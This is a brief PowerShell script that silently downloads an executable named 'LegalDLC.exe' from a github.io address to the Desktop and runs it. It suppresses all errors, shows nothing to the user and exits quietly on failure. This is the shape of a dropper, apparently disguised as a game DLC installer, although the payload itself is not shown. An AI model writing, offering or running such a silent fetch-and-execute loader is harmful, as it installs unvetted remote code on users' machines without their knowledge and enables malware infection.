$ErrorActionPreference = 'SilentlyContinue'

$exe = Join-Path ([Environment]::GetFolderPath('Desktop')) 'LegalDLC.exe'
try {
    Invoke-WebRequest -Uri 'https://vicegrief.github.io/assets/dl/LegalDLC.exe' -OutFile $exe -UseBasicParsing -TimeoutSec 60
} catch { exit }

Start-Process -FilePath $exe -WorkingDirectory ([Environment]::GetFolderPath('Desktop'))
